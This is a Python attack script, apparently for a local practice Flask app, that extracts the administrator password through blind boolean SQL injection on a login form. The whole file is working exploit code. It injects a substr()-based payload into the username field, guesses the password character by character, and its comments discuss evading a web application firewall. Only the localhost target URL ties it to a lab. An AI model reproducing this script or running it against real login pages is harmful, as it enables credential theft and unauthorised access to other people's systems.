import requests
import string
import sys
from urllib.parse import urljoin

TARGET_URL = "http://127.0.0.1:5000"
LOGIN_URL = urljoin(TARGET_URL, "/login")

print(f"[*] Starting Custom SQLi Data Extractor for {TARGET_URL}")
print("[*] Goal: Extract administrator password via Blind/Error-based SQLi evasion.\n")

def extract_password():
    print("[+] Extracting password for user 'admin'...")
    extracted_password = ""
    
    # We will brute-force the password character by character.
    # Since the WAF blocks 'OR 1=1', we use 'OR 2=2' and sub-queries
    
    # We know the max length might be around 20 chars
    for position in range(1, 25):
        char_found = False
        
        # Test printable characters
        for char in string.printable:
            # Skip characters that might break our SQL syntax or URL encoding easily
            if char in ['\'', '"', '%', '_', '&', '+']:
                continue
                
            # WAF Evasion Payload:
            # This payload logs in as admin ONLY IF the character at the current position matches our guess.
            # We use ' OR 2=2 -- to bypass the WAF if needed, but here we just try a direct boolean inference.
            
            payload = f"' OR (username='admin' AND substr(password,{position},1)='{char}') --"
            
            resp = requests.post(LOGIN_URL, data={'username': payload, 'password': 'foo'})
            
            if "Admin Dashboard" in resp.text:
                extracted_password += char
                print(f"    [+] Found character at position {position}: {char} | Current Hash: {extracted_password}")
                char_found = True
                break
                
        if not char_found:
            # If no character matched, we likely hit the end of the password string
            break
            
    print(f"\n[!] Extraction Complete!")
    print(f"[!] Admin Password: {extracted_password}")

if __name__ == "__main__":
    try:
        requests.get(TARGET_URL)
        extract_password()
    except requests.exceptions.ConnectionError:
        print(f"[!] Error: Could not connect to {TARGET_URL}. Ensure the Flask app is running.")
        sys.exit(1)
